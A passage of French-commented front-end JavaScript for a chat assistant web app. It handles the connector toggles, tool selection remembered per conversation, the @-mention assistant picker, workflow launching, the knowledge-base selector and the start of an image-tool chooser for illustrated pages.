    // Clic sur la ligne entière = toggle (confort), le switch gère son propre clic
    document.getElementById('plusMenuWebRow')?.addEventListener('click', e => {
        if (e.target.closest('.ios-switch') || !webToggle) return;
        webToggle.checked = !webToggle.checked;
        webToggle.dispatchEvent(new Event('change'));
    });
    // Connecteur non connecté (data-reason="connect") : la ligne mène aux
    // Réglages → Comptes connectés — droit sur la carte du service quand la
    // connexion a EXPIRÉ (data-reason="reconnect", ancre = clé du connecteur).
    // Sinon clic sur la ligne = bascule du switch.
    connectorRows.forEach(c => {
        c.row.addEventListener('click', e => {
            if (c.row.dataset.disabled === '1') {
                const reason = c.row.dataset.reason;
                if (reason === 'connect')   window.location.href = '/settings/connections';
                if (reason === 'reconnect') window.location.href = '/settings/connections#connector-' + c.name.replace(':', '-');
                return;
            }
            if (e.target.closest('.ios-switch')) return;
            c.toggle.checked = !c.toggle.checked;
            c.toggle.dispatchEvent(new Event('change'));
        });
    });

    // Modèle courant sans function-calling : la ligne reste visible et
    // cliquable (l'activer ouvre la modale de bascule), seul le libellé
    // prévient. Un connecteur déjà allumé au moment où l'utilisateur choisit un
    // modèle incompatible est éteint — le serveur l'ignorerait de toute façon —
    // sans perdre le préréglage, rétabli au retour sur un modèle compatible.
    const MODEL_BLOCKED_HINT  = t('Nécessite un modèle compatible');
    const MODEL_BLOCKED_TITLE = window.PROFILE_LOCKED_LLM
        ? t('Le modèle imposé par cet assistant ne sait pas piloter les connecteurs')
        : t('Ce modèle ne sait pas piloter les connecteurs — cliquer pour choisir un modèle compatible');
    window.syncConnectorCompat = function () {
        const toolOk = modelSupportsTools();
        connectorRows.forEach(c => {
            const notConnected = c.row.dataset.disabled === '1';
            const blocked      = !toolOk && !notConnected;
            c.row.title = blocked ? MODEL_BLOCKED_TITLE : c.row.dataset.baseTitle;
            // Description masquée dans le menu, SAUF quand elle est une
            // information : ici, le modèle ne sait pas piloter les connecteurs.
            c.row.classList.toggle('is-blocked', blocked);
            const hint = c.row.querySelector('.plus-menu-hint');
            if (hint) hint.textContent = blocked ? MODEL_BLOCKED_HINT : c.row.dataset.baseHint;
            if (notConnected) return;
            if (!toolOk && c.toggle.checked) {
                persistPaused = true;
                c.toggle.checked = false;
                c.toggle.dispatchEvent(new Event('change'));
                persistPaused = false;
            } else if (toolOk && !c.toggle.checked) {
                restoreConnectorToggle(c.name);
            }
        });
        syncOptionIndicators();
    };
    window.syncConnectorCompat();

    // Chip d'outil actif : témoin amovible dans la barre, menu fermé
    const chip = document.getElementById('toolChip');
    const clearSelectedStyles = () =>
        panel.querySelectorAll('.tool-picker-item.is-selected').forEach(i => {
            i.classList.remove('is-selected');
            i.setAttribute('aria-checked', 'false'); // role="menuitemradio" : l'état doit suivre
        });
    function setToolChip(tool) {
        if (!chip) return;
        if (!tool) { chip.hidden = true; return; }
        document.getElementById('toolChipName').textContent = tool.name;
        chip.hidden = false;
    }
    document.getElementById('toolChipRemove')?.addEventListener('click', () => {
        // Croix de la pastille = l'utilisateur éteint l'outil : le choix
        // mémorisé pour cette conversation disparaît avec lui.
        applySelectedTool(null);
    });

    // ---- Mémoire de l'outil actif, PAR CONVERSATION ----
    // Un outil engagé — clic du picker OU suggestion acceptée, c'est le même
    // état — le reste pour toute la conversation : messages suivants,
    // rechargement de page, aller-retour entre conversations. Il ne s'éteint
    // que sur un geste explicite (re-clic dans le menu, croix de la pastille).
    // Règle identique pour TOUS les types d'outils : on affine une image, un
    // site, un itinéraire ou une vidéo de la même façon.
    // Même patron que les préréglages de connecteurs : clé par utilisateur
    // (navigateur partagé = pas de fuite entre comptes), écriture best-effort.
    const TOOL_PREFS_KEY = 'toolPrefs:' + (window.CURRENT_USER_ID ?? 'anon');
    const MAX_TOOL_PREFS = 50;   // borne du stockage : conversations les plus récentes
    const DRAFT_KEY      = 'draft'; // message tapé avant la création de la conversation

    const convKey = () => String(convId() || '') || DRAFT_KEY;
    const readToolPrefs = () => {
        try { return JSON.parse(localStorage.getItem(TOOL_PREFS_KEY) || '{}') || {}; }
        catch { return {}; }
    };
    const writeToolPrefs = (prefs) => {
        try { localStorage.setItem(TOOL_PREFS_KEY, JSON.stringify(prefs)); }
        catch { /* quota plein ou navigation privée : pas de persistance, tant pis */ }
    };
    function rememberTool(tool) {
        const prefs = readToolPrefs();
        const key   = convKey();
        if (tool) prefs[key] = { id: tool.id, type: tool.type, ts: Date.now() };
        else delete prefs[key];
        // Purge des conversations les plus anciennes : sans borne, le stockage
        // grossirait indéfiniment au fil des conversations.
        const keys = Object.keys(prefs).sort((a, b) => (prefs[a]?.ts || 0) - (prefs[b]?.ts || 0));
        while (keys.length > MAX_TOOL_PREFS) delete prefs[keys.shift()];
        writeToolPrefs(prefs);
    }

    // Un item du menu → l'objet outil consommé par submitForm. Le provider et
    // le modèle ne vivent que dans window.VIDEO_TOOLS (promptVideoSettings les
    // exige), d'où la jointure ici et non dans le DOM.
    function toolFromItem(item) {
        const type = item.dataset.type;
        const toolDef = type === 'video' ? videoToolsMap.get(String(item.dataset.id)) : null;
        return {
            id: item.dataset.id,
            type,
            name: item.dataset.name,
            provider: toolDef?.provider || '',
            model: toolDef?.model || '',
        };
    }
    // Premier item disponible parmi `types` ; `preferId` = outil exact voulu.
    function findToolItem(types, preferId = null) {
        let item = preferId
            ? panel.querySelector(`.tool-picker-item[data-id="${preferId}"]:not([data-disabled="1"])`)
            : null;
        if (item && !(types || []).includes(item.dataset.type)) item = null;
        if (item) return item;
        for (const t of (types || [])) {
            item = panel.querySelector(`.tool-picker-item[data-type="${t}"]:not([data-disabled="1"])`);
            if (item) return item;
        }
        return null;
    }

    // SOURCE UNIQUE de l'état « outil actif » : variable, surlignage du menu,
    // pastille et mémoire. `persist = false` pour une restauration — elle
    // rejoue une intention passée, elle n'en exprime aucune (même raisonnement
    // que persistPaused côté connecteurs).
    function applySelectedTool(tool, persist = true) {
        selectedTool = tool;
        clearSelectedStyles();
        if (tool) {
            const item = panel.querySelector(`.tool-picker-item[data-id="${tool.id}"]`);
            item?.classList.add('is-selected');
            item?.setAttribute('aria-checked', 'true');
        }
        setToolChip(tool);
        if (persist) rememberTool(tool);
    }

    // Arme un outil comme un clic du picker (suggestion acceptée, mode
    // itération d'une page HTML). Un outil déjà engagé n'est JAMAIS écrasé :
    // le choix en cours prime sur toute proposition automatique.
    window.armToolFromPicker = function (types, preferId = null) {
        if (selectedTool) return false;
        const item = findToolItem(types, preferId);
        if (!item) return false;
        applySelectedTool(toolFromItem(item));
        return true;
    };

    // Rejoue le choix mémorisé pour la conversation affichée. Faux si rien
    // n'est mémorisé ou si l'outil n'est plus disponible (retiré par un
    // administrateur, dernier test en échec) — on n'arme alors rien plutôt que
    // d'envoyer le prochain message vers un outil mort.
    window.restoreToolForConversation = function () {
        const pref = readToolPrefs()[convKey()];
        if (!pref) return false;
        // L'outil EXACT, jamais un remplaçant du même type : basculer en
        // silence sur un autre générateur ne serait pas le choix mémorisé.
        const item = panel.querySelector(`.tool-picker-item[data-id="${pref.id}"]:not([data-disabled="1"])`);
        if (!item || item.dataset.type !== pref.type) return false;
        applySelectedTool(toolFromItem(item), false);
        return true;
    };
    // Aucun choix mémorisé pour la conversation affichée : la pastille de la
    // conversation précédente doit disparaître, sans rien effacer en mémoire.
    window.clearSelectedTool = function () {
        if (selectedTool) applySelectedTool(null, false);
    };
    // La conversation vient d'être créée : le choix fait sur le brouillon la
    // suit (sinon l'outil serait perdu au premier message d'une conversation).
    window.carryToolChoiceToConversation = function () {
        const prefs = readToolPrefs();
        if (prefs[DRAFT_KEY]) {
            delete prefs[DRAFT_KEY];
            writeToolPrefs(prefs);
        }
        if (selectedTool) rememberTool(selectedTool);
    };

    // Sélection d'un outil (re-clic sur l'outil actif = désélection)
    panel.querySelectorAll('.tool-picker-item').forEach(item => {
        bindActivate(item, () => {
            if (item.dataset.disabled === '1') return;
            const wasSelected = item.classList.contains('is-selected');
            applySelectedTool(wasSelected || !item.dataset.id ? null : toolFromItem(item));
            close();
        });
    });

    // Conversation affichée au chargement de la page (rendu serveur).
    syncToolForConversation();
})();

// ---- Sélecteur d'assistants (icône personnes sous la pilule) ----
(function () {
    const btn  = document.getElementById('assistantPickerBtn');
    const list = document.getElementById('assistantPickerList');
    if (!btn || !list) return;

    const items   = Array.from(list.querySelectorAll('.assistant-picker-item'));
    const header  = document.getElementById('assistantPickerHeader');
    const empty   = document.getElementById('assistantPickerEmpty');
    const labels  = Array.from(list.querySelectorAll('.picker-section-label')).filter(l => l !== header);
    const HEADER_DEFAULT = header?.textContent || t('Démarrer avec un assistant');

    // ---- Mention « @ » dans le composer ----
    // La liste du bouton robot EST la liste de la mention : mêmes lignes,
    // donc même périmètre d'accès (assistants du groupe, personnels, globaux)
    // sans second rendu à tenir à jour. On ne fait que filtrer et surligner.
    // `mention` = null hors mode mention, sinon les bornes du jeton `@…` dans
    // le textarea (pour le retirer à la validation).
    let mention = null;

    const close = () => {
        list.style.display = 'none';
        btn.setAttribute('aria-expanded', 'false');
        if (mention) resetFilter();
        mention = null;
    };

    // Accents et casse ignorés : « @mia », « @MIA », « @mîa » se valent.
    const norm = (s) => (s || '')
        .toLowerCase()
        .normalize('NFD')
        .replace(/[̀-ͯ]/g, '');

    // Un assistant sort si la requête préfixe son nom OU un de ses mots
    // (« @mode » trouve « MIA : mode d'emploi »), à défaut si elle y apparaît.
    const matches = (name, query) => {
        const q = norm(query);
        if (q === '') return true;
        const n = norm(name);
        return n.startsWith(q)
            || n.split(/[^a-z0-9]+/).some(w => w !== '' && w.startsWith(q))
            || n.includes(q);
    };

    const resetFilter = () => {
        items.forEach(i => { i.hidden = false; i.classList.remove('is-active'); });
        labels.forEach(l => { l.hidden = false; });
        if (empty)  empty.hidden = true;
        if (header) { header.textContent = HEADER_DEFAULT; header.hidden = false; }
    };

    // Un libellé de section sans aucune ligne visible en dessous n'a plus
    // lieu d'être : sinon « Mes assistants personnels » surmonte le vide.
    const syncSectionLabels = () => {
        labels.forEach(label => {
            let visible = false;
            for (let el = label.nextElementSibling; el; el = el.nextElementSibling) {
                if (el.classList.contains('picker-section-label')) break;
                if (el.classList.contains('assistant-picker-item') && !el.hidden) { visible = true; break; }
            }
            label.hidden = !visible;
        });
    };

    const visibleItems = () => items.filter(i => !i.hidden);

    const setActive = (item) => {
        items.forEach(i => i.classList.toggle('is-active', i === item));
        item?.scrollIntoView({ block: 'nearest' });
    };

    const moveActive = (delta) => {
        const shown = visibleItems();
        if (shown.length === 0) return;
        const cur = shown.indexOf(list.querySelector('.assistant-picker-item.is-active'));
        setActive(shown[(cur + delta + shown.length) % shown.length]);
    };

    // Jeton `@…` sous le curseur. Exigences : le `@` ouvre un mot (début de
    // message ou espace avant) — sinon une adresse email ouvrirait la liste —
    // et le curseur est bien à la fin du jeton, pas en pleine relecture.
    const mentionToken = () => {
        if (!msgInput || document.activeElement !== msgInput) return null;
        const pos = msgInput.selectionStart ?? 0;
        if (pos !== (msgInput.selectionEnd ?? pos)) return null;
        const m = msgInput.value.slice(0, pos).match(/(?:^|\s)@([^\s@]{0,40})$/);
        return m ? { query: m[1], start: pos - m[1].length - 1, end: pos } : null;
    };

    const openMention = (token) => {
        mention = token;
        items.forEach(i => { i.hidden = !matches(i.dataset.name || '', token.query); });
        syncSectionLabels();
        const shown = visibleItems();
        if (empty)  empty.hidden = shown.length > 0;
        if (header) header.textContent = shown.length > 0
            ? t('Basculer vers un assistant')
            : HEADER_DEFAULT;
        // Seuls des workflows répondent : leur section se suffit (pas
        // d'en-tête « Basculer vers un assistant » au-dessus de rien).
        if (header) header.hidden = shown.length > 0 && shown.every(i => i.dataset.workflowId);
        setActive(shown[0] || null);
        window.closeComposerPopovers('assistant');
        list.style.display = '';
        window.fitComposerPopover(list);
        btn.setAttribute('aria-expanded', 'true');
    };

    const syncMention = () => {
        const token = mentionToken();
        if (token) { openMention(token); return; }
        if (mention) close();
    };

    // Validation : le `@nom` est une commande de navigation, pas du contenu —
    // on le retire du texte AVANT `startWithAssistant`, qui met le reste du
    // brouillon de côté et le restaure dans la nouvelle conversation.
    const applyMention = (item) => {
        if (mention && msgInput) {
            const v = msgInput.value;
            msgInput.value = v.slice(0, mention.start) + v.slice(mention.end).replace(/^[ \t]+/, '');
            const caret = mention.start;
            msgInput.setSelectionRange(caret, caret);
            // Redimensionnement du textarea et état du bouton Envoyer : on
            // laisse les listeners existants faire, pas de logique en double.
            msgInput.dispatchEvent(new Event('input', { bubbles: true }));
        }
        close();
        if (item.dataset.workflowId) { launchWorkflowFromChat(item.dataset.workflowId); return; }
        if (item.dataset.id) startWithAssistant(item.dataset.id);
    };

    if (msgInput) {
        msgInput.addEventListener('input', syncMention);
        msgInput.addEventListener('click', syncMention);
        msgInput.addEventListener('keyup', e => {
            if (['ArrowLeft', 'ArrowRight', 'Home', 'End'].includes(e.key)) syncMention();
        });
        // Volontairement pas de fermeture au `blur` : cliquer une ligne de la
        // liste fait perdre le focus au textarea AVANT le clic, et `mention`
        // serait déjà remis à null — le « @nom » ne serait pas retiré. La
        // fermeture est assurée par le clic hors du picker (plus bas).

        // Capture sur `document` : les touches de navigation doivent être
        // interceptées AVANT le listener d'envoi posé sur le textarea (sur le
        // nœud cible, capture et bulle partent dans l'ordre d'ajout — passer
        // par un ancêtre en capture est le seul moyen de passer devant).
        document.addEventListener('keydown', e => {
            if (!mention || e.target !== msgInput) return;
            if (e.key === 'Escape') {
                e.stopPropagation();
                e.preventDefault();
                close();
                return;
            }
            if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
                if (visibleItems().length === 0) return;
                e.stopPropagation();
                e.preventDefault();
                moveActive(e.key === 'ArrowDown' ? 1 : -1);
                return;
            }
            if (e.key === 'Enter' || e.key === 'Tab') {
                const active = list.querySelector('.assistant-picker-item.is-active:not([hidden])');
                // Aucune correspondance : on ne confisque pas la touche, le
                // message part normalement (« @truc » n'est alors que du texte).
                if (!active) return;
                e.stopPropagation();
                e.preventDefault();
                applyMention(active);
            }
        }, true);
    }

    btn.addEventListener('click', e => {
        e.stopPropagation();
        const willOpen = list.style.display === 'none';
        window.closeComposerPopovers('assistant');
        mention = null;
        resetFilter();
        list.style.display = willOpen ? '' : 'none';
        if (willOpen) window.fitComposerPopover(list);
        btn.setAttribute('aria-expanded', willOpen ? 'true' : 'false');
    });

    // Lance un workflow : sa fenêtre de lancement (workflows.js), avec les
    // fichiers joints dans la zone de saisie comme pièces de départ (dans
    // l'ordre des champs fichier) et le texte saisi dans le premier champ
    // texte. Le workflow écrit dans SA conversation : on y va une fois lancé.
    async function launchWorkflowFromChat(workflowId) {
        if (!window.MiaWorkflowLaunch || !await ensureSessionActive()) return;
        try {
            const res = await fetch('/workflows/' + encodeURIComponent(String(workflowId)) + '/form', { headers: { Accept: 'application/json' } });
            const j = await res.json();
            if (!j.ok) { showToast(j.error || t('Ce workflow ne peut pas être lancé.'), 'error'); return; }
            const form = j.form;
            const files = {};
            const values = {};
            const queue = pendingFiles.slice();
            (form.fields || []).forEach((f) => {
                if (f.type === 'file' && queue.length) {
                    const pf = queue.shift();
                    files[f.key] = { token: pf.token, name: pf.name };
                }
            });
            const text = (msgInput?.value || '').trim();
            const textField = (form.fields || []).find((f) => f.type === 'longtext' || f.type === 'text');
            if (text && textField) values[textField.key] = text;
            window.MiaWorkflowLaunch.openWithForm(form, {
                files, values, trigger: 'chat',
                onLaunched: (r) => {
                    clearFiles();
                    if (msgInput) { msgInput.value = ''; msgInput.dispatchEvent(new Event('input', { bubbles: true })); }
                    // La discussion d'abord : on suit l'exécution dans sa conversation.
                    window.location.href = r.conversation_url || r.url;
                },
            });
        } catch (_) {
            showToast(t('Ce workflow ne peut pas être lancé.'), 'error');
        }
    }

    // Démarre une conversation avec l'assistant choisi. Le brouillon en cours
    // est conservé (sessionStorage) et restauré après le rechargement.
    async function startWithAssistant(profileId) {
        if (!await ensureSessionActive()) return;
        const draft = msgInput?.value || '';
        try {
            if (draft.trim() !== '') sessionStorage.setItem('composerDraft', draft);
        } catch (_) {}
        btn.disabled = true;
        const fd = new FormData();
        fd.append('llm', llmSelect?.value || '');
        fd.append('profile_id', String(profileId));
        // Même report que createConversation — ici il n'y a pas d'alternative :
        // la page est rechargée juste après, plus aucun JavaScript ne pourrait
        // reporter le choix.
        window.kbDraftAppend?.(fd);
        try {
            const res = await fetchWithSessionGuard('/chat/new', { method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd, redirect: 'follow' });
            window.kbDraftClear?.();
            window.location.href = res.url || '/';
        } catch (err) {
            btn.disabled = false;
            if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
        }
    }

    items.forEach(item => {
        // En mode mention, le clic doit AUSSI retirer le « @nom » du texte :
        // même issue que la validation au clavier, un seul chemin.
        const go = () => {
            if (mention) { applyMention(item); return; }
            close();
            if (item.dataset.workflowId) { launchWorkflowFromChat(item.dataset.workflowId); return; }
            if (item.dataset.id) startWithAssistant(item.dataset.id);
        };
        item.addEventListener('click', go);
        item.addEventListener('keydown', e => {
            if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); go(); }
        });
    });

    document.addEventListener('click', e => {
        // Le composer est exclu : son propre listener vient de (ré)ouvrir la
        // mention sous le curseur, la refermer ici l'annulerait aussitôt.
        if (!e.target.closest('#assistantPicker') && e.target !== msgInput) close();
    });
})();

// ---- Sélecteur de bases de connaissances (composer) ----
// Les bases cochées S'AJOUTENT à celles de l'assistant et valent pour toute la
// conversation. La vérité vit CÔTÉ SERVEUR (table conversation_knowledge_bases,
// migration 069) : cet écran n'en est que le reflet, et ne bascule jamais avant
// le OK serveur — patron de togglePinConv.
(function () {
    const btn   = document.getElementById('kbPickerBtn');
    const panel = document.getElementById('kbPickerPanel');
    const list  = document.getElementById('kbPickerList');
    if (!btn || !panel || !list) return;   // aucune base : le bouton n'est pas rendu

    const count = document.getElementById('kbPickerCount');
    const hint  = document.getElementById('kbPickerHint');
    const CFG   = window.KB_PICKER || { max: 3, selected: [], profile: [] };
    const MAX   = Number(CFG.max) || 3;
    // Clé par COMPTE (navigateur partagé), comme toolPrefs/connectorPrefs. Une
    // simple liste d'ids : ce brouillon ne sert qu'à la conversation pas encore
    // créée, toute conversation réelle a sa vérité en base.
    const DRAFT_KEY = 'kbDraft:' + (window.CURRENT_USER_ID ?? 'anon');

    let selected  = (CFG.selected || []).map(Number);   // = dernier OK serveur
    let profileKb = CFG.profile  || [];
    let reqSeq    = 0;                                  // garde anti-réponse tardive

    // ---- Ouverture / fermeture ----
    const open  = () => { panel.hidden = false; window.fitComposerPopover(panel); btn.setAttribute('aria-expanded', 'true'); };
    const close = () => { panel.hidden = true;  btn.setAttribute('aria-expanded', 'false'); };
    window.closeKbPicker = close;

    btn.addEventListener('click', e => {
        e.stopPropagation();
        window.closeComposerPopovers('kb');
        panel.hidden ? open() : close();
    });
    document.addEventListener('click', e => { if (!e.target.closest('#kbPicker')) close(); });
    document.addEventListener('keydown', e => { if (e.key === 'Escape') close(); });
    // Largeur seulement : cf. le menu « + » (le clavier qui se ferme émet
    // `resize` sur Android).
    let lastWidth = window.innerWidth;
    window.addEventListener('resize', () => {
        if (window.innerWidth === lastWidth) return;
        lastWidth = window.innerWidth;
        close();
    });

    // ---- Brouillon (conversation pas encore créée) ----
    // null = aucun brouillon : c'est ce qui distingue « rien choisi encore »
    // (les bases cochées par défaut s'appliquent) de « tout décoché » (le
    // choix de l'utilisateur, respecté).
    const readDraftRaw = () => {
        let raw = null;
        try { raw = localStorage.getItem(DRAFT_KEY); }
        catch (_) { return null; }
        if (raw === null) return null;
        try { return (JSON.parse(raw) || []).map(Number); }
        catch (_) { return []; }
    };
    const readDraft = () => readDraftRaw() || [];
    const writeDraft = (ids) => {
        try { localStorage.setItem(DRAFT_KEY, JSON.stringify(ids)); }
        catch (_) {}
    };
    const clearDraft = () => {
        try { localStorage.removeItem(DRAFT_KEY); }
        catch (_) {}
    };
    // `kb_draft` dit au serveur que le brouillon a voyagé — même vide. Sans
    // lui, create() pose les bases cochées par défaut.
    window.kbDraftAppend = (fd) => {
        fd.append('kb_draft', '1');
        readDraft().forEach(id => fd.append('kb_ids[]', String(id)));
    };
    window.kbDraftClear  = () => { clearDraft(); };

    // ---- Rendu : SEUL endroit qui écrit dans le DOM ----
    const esc = (texte) => { const d = document.createElement('div'); d.textContent = texte; return d.innerHTML; };

    function renderLockedRows() {
        // On purge TOUTES les lignes verrouillées, y compris celles rendues par
        // le serveur : sans quoi le premier render() empilerait ses propres
        // lignes par-dessus et l'assistant apparaîtrait deux fois. Le serveur
        // les rend pour le premier affichage (et sans JavaScript) ; passé
        // l'amorçage, `profileKb` en est la seule source — il change à chaque
        // conversation, le DOM initial non.
        list.querySelectorAll('.kb-picker-row[data-locked="1"]').forEach(el => el.remove());
        const first = list.querySelector('.picker-section-label');
        // Insérées en tête, comme au rendu serveur : ces bases sont imposées,
        // elles se lisent avant celles qu'on peut cocher.
        let after = first;
        profileKb.forEach(kb => {
            const li = document.createElement('li');
            li.className = 'kb-picker-row is-locked';
            li.dataset.kbId    = String(kb.id);
            li.dataset.locked  = '1';
            li.dataset.disabled = '1';
            li.dataset.injected = '1';
            li.dataset.name    = String(kb.name || '').toLowerCase();
            li.title = t("Base de l'assistant : toujours interrogée, elle ne se retire pas ici.");
            li.innerHTML =
                '<label class="kb-picker-label"><input type="checkbox" checked disabled>' +
                '<span class="kb-picker-meta"><span class="kb-picker-name">' + esc(String(kb.name || '')) + '</span>' +
                '<span class="kb-picker-sub">Fournie par l\'assistant</span></span></label>' +
                '<span class="kb-picker-badge kb-picker-badge-lock">Assistant</span>';
            after.insertAdjacentElement('afterend', li);
            after = li;
        });
        // Une base devenue « de l'assistant » ne doit plus figurer en double
        // dans la liste cochable (l'admin a pu la rattacher entre-temps).
        const locked = new Set(profileKb.map(k => Number(k.id)));
        list.querySelectorAll('.kb-picker-row[data-locked="0"]').forEach(row => {
            row.hidden = locked.has(Number(row.dataset.kbId));
        });
    }

    function render() {
        renderLockedRows();
        const atMax = selected.length >= MAX;

        list.querySelectorAll('.kb-picker-row[data-locked="0"]').forEach(row => {
            const id    = Number(row.dataset.kbId);
            const input = row.querySelector('input[type="checkbox"]');
            const off   = row.dataset.disabled === '1';
            const on    = selected.includes(id);
            if (input) input.checked = on;
            // Plafond atteint : seules les lignes NON cochées se ferment — on
            // doit toujours pouvoir décocher pour faire de la place.
            const capped = atMax && !on && !off;
            row.classList.toggle('is-capped', capped);
            if (input && !off) input.disabled = capped;
        });

        if (count) {
            // La pastille ne compte QUE les bases de l'utilisateur : la pastille
            // d'un contrôle reflète ce que ce contrôle change. Celles de
            // l'assistant sont déjà signalées par le badge « RAG ».
            count.hidden = selected.length === 0;
            count.textContent = String(selected.length);
        }
        btn.title = t('Bases de connaissances')
            + (selected.length ? ' — ' + selected.length + ' choisie' + (selected.length > 1 ? 's' : '') : '')
            + (profileKb.length ? ', ' + profileKb.length + ' de l\'assistant' : '');

        if (hint) {
            hint.classList.toggle('is-reached', atMax);
            hint.textContent = atMax
                ? MAX + t(' bases maximum — décochez-en une pour en ajouter')
                : MAX + t(' bases maximum');
        }
    }

    // ---- Enregistrement ----
    // Immédiat, sans débounce : un délai laisserait envoyer un message avant que
    // l'écriture ne parte, et c'est précisément la course qui compte ici. Le
    // double-clic est couvert par la garde de séquence, pas par un délai.
    async function commit(nextIds) {
        const cid = convId();
        if (!cid) {                       // conversation pas encore créée
            selected = nextIds;
            writeDraft(nextIds);
            render();
            return;
        }
        const seq = ++reqSeq;
        panel.classList.add('is-saving');
        try {
            const fd = new FormData();
            nextIds.forEach(id => fd.append('kb_ids[]', String(id)));
            const res  = await fetchWithSessionGuard(`/chat/${cid}/knowledge-bases`, {
                method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
            });
            const data = await res.json().catch(() => ({}));
            if (seq !== reqSeq) return;   // une bascule plus récente a gagné
            if (!res.ok || !data.ok) {
                showToast(data.error || t('Enregistrement impossible'), 'error');
                render();
                return;
            }
            // La VÉRITÉ vient du serveur, jamais de l'optimisme du clic.
            selected = (data.kb_ids || []).map(Number);
            render();
            // Une table permanente cochée ou décochée : la puce « Tables » et
            // le volet suivent (work-tables.js).
            try { document.dispatchEvent(new CustomEvent('mia:kb-selection-changed')); } catch (_e) { /* best-effort */ }
            if (data.capped) showToast(t('{n} bases maximum par conversation.', { n: data.max || MAX }), 'info');
            else if ((data.rejected || []).length) {
                showToast(t("Une base n'a pas pu être ajoutée : déjà fournie par l'assistant, ou plus accessible."), 'info');
            }
        } catch (err) {
            if (err instanceof Error && err.message === 'SESSION_EXPIRED') return;
            if (seq === reqSeq) { showToast(t('Enregistrement impossible'), 'error'); render(); }
        } finally {
            if (seq === reqSeq) panel.classList.remove('is-saving');
        }
    }

    list.addEventListener('change', e => {
        const input = e.target;
        if (!input || input.type !== 'checkbox') return;
        const row = input.closest('.kb-picker-row');
        if (!row || row.dataset.locked === '1' || row.dataset.disabled === '1') return;

        const id      = Number(row.dataset.kbId);
        const wantOn  = !selected.includes(id);
        const nextIds = wantOn ? selected.concat([id]) : selected.filter(x => x !== id);
        // La case native s'est cochée d'elle-même : on la remet AUSSITÔT à
        // l'état connu, l'écran ne montre donc jamais un choix non enregistré.
        render();
        commit(nextIds);
    });

    // ---- Changement de conversation (charge déjà présente dans /chat/{id}/json) ----
    window.syncKbForConversation = (payload) => {
        selected  = (payload?.selected || []).map(Number);
        profileKb = payload?.profile  || [];
        render();
    };

    // Départ. Sans conversation, l'état vient du brouillon (l'utilisateur a pu
    // cocher puis recharger l'accueil) — restreint aux bases réellement
    // présentes et cochables, une base supprimée entre-temps ne doit pas rester
    // en attente d'être envoyée à la création. Avec une conversation, le serveur
    // a déjà tout rendu et le brouillon n'a plus de sens : on le purge, sinon il
    // ressurgirait à la prochaine conversation créée.
    if (!convId()) {
        const cochables = new Set(
            Array.from(list.querySelectorAll('.kb-picker-row[data-locked="0"][data-disabled="0"]'))
                 .map(row => Number(row.dataset.kbId))
        );
        // Pas encore de brouillon : on part des bases cochées par défaut pour
        // les groupes du compte (décochables comme les autres).
        const draft = readDraftRaw();
        let start = draft === null ? (CFG.defaults || []).map(Number) : draft;
        // « Interroger dans le chat » (page d'une base) : elle passe en tête,
        // puis l'adresse est nettoyée (un rechargement ne la recoche pas).
        const pre = Number(CFG.preselect) || 0;
        if (pre > 0 && cochables.has(pre)) {
            start = [pre].concat(start.filter(id => id !== pre));
            try {
                const url = new URL(window.location.href);
                url.searchParams.delete('kb');
                history.replaceState(history.state, '', url.pathname + url.search + url.hash);
            } catch (_) {}
        }
        selected = start.filter(id => cochables.has(id)).slice(0, MAX);
        writeDraft(selected);
    } else {
        clearDraft();
    }
    render();
})();

// ---- Restauration du brouillon après ouverture d'un assistant ----
(function () {
    let draft = null;
    try {
        draft = sessionStorage.getItem('composerDraft');
        if (draft !== null) sessionStorage.removeItem('composerDraft');
    } catch (_) {}
    if (draft && msgInput && msgInput.value.trim() === '') {
        msgInput.value = draft;
        msgInput.dispatchEvent(new Event('input'));
        msgInput.focus();
        try { msgInput.selectionStart = msgInput.selectionEnd = msgInput.value.length; } catch (_) {}
    }
})();

// =========================================================
// GÉNÉRATION DE PAGE HTML
// =========================================================
let currentHtmlContent = '';
let currentHtmlMsgId   = null;
let currentHtmlPreviewUrl = null;
let htmlEditMode = false;            // mode « Éditer » de l'aperçu HTML
let htmlImagePickerMode = 'insert';  // insertion demandée par l'éditeur : insert | replace
let htmlSaveStateTimer = null;
let currentVideoUrl    = '';
let currentVideoMsgId  = null;
let currentVideoMeta   = null;
let currentVideoFilename = 'video.mp4';

// Sélecteur de l'outil image pour « Site illustré » (choix utilisateur au chat).
// Les outils dont le fournisseur n'a pas de clé API enregistrée sont grisés/désactivés.
// Défaut = outil image de la config admin si présent et branché, sinon 1er branché.
function promptIllustratedImageTool(htmlTool) {
    return new Promise(resolve => {
        const esc = s => String(s == null ? '' : s).replace(/[&<>"']/g, c => ({ '&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;' }[c]));
        const tools = (window.IMAGE_TOOLS || []);

        let defaultId = '';
        let defaultStyle = ''; // style par défaut configuré en admin (directive)
        try {
            const full = htmlToolsMap.get(String(htmlTool.id));
            const cfg = full && full.config_json ? JSON.parse(full.config_json) : {};
            if (cfg.image_tool_id) defaultId = String(cfg.image_tool_id);
            if (cfg.image_style) defaultStyle = String(cfg.image_style);
        } catch (_) {}
        const connected = tools.filter(outil => outil.connected);
        // Utilisables : branchés ET en service. `retired` porte la raison
        // (traduite côté serveur) quand le modèle est arrêté par son fournisseur.
        const usable = connected.filter(outil => !outil.retired);
        if (!defaultId || !usable.some(outil => String(outil.id) === defaultId)) {
            defaultId = usable.length ? String(usable[0].id) : '';
        }

        const rowsHtml = tools.length
            ? tools.map(outil => {
                const id = String(outil.id);
                const ok = outil.connected && !outil.retired;
                const sub = outil.retired
                    ? esc(outil.retired)
                    : (outil.connected ? `${esc(outil.provider)} · ${esc(outil.model)}` : t('pas de clé API enregistrée'));
                return `<label class="illus-tool-row${ok ? '' : ' is-disabled'}">
                    <input type="radio" name="illus_image_tool" value="${id}" ${id === defaultId ? 'checked' : ''} ${ok ? '' : 'disabled'}>
                    <span class="illus-tool-meta">
                        <span class="illus-tool-name">🖼 ${esc(outil.name)}</span>
                        <span class="illus-tool-sub">${sub}</span>
                    </span>
                </label>`;
            }).join('')
            : `<p class="illus-modal-note">Aucun outil image disponible. La page sera générée avec des visuels de remplacement.</p>`;

        const noneConnected = tools.length > 0 && connected.length === 0;

        // Styles graphiques : SOURCE UNIQUE = window.IMAGE_STYLES (config/tools_catalog.php).
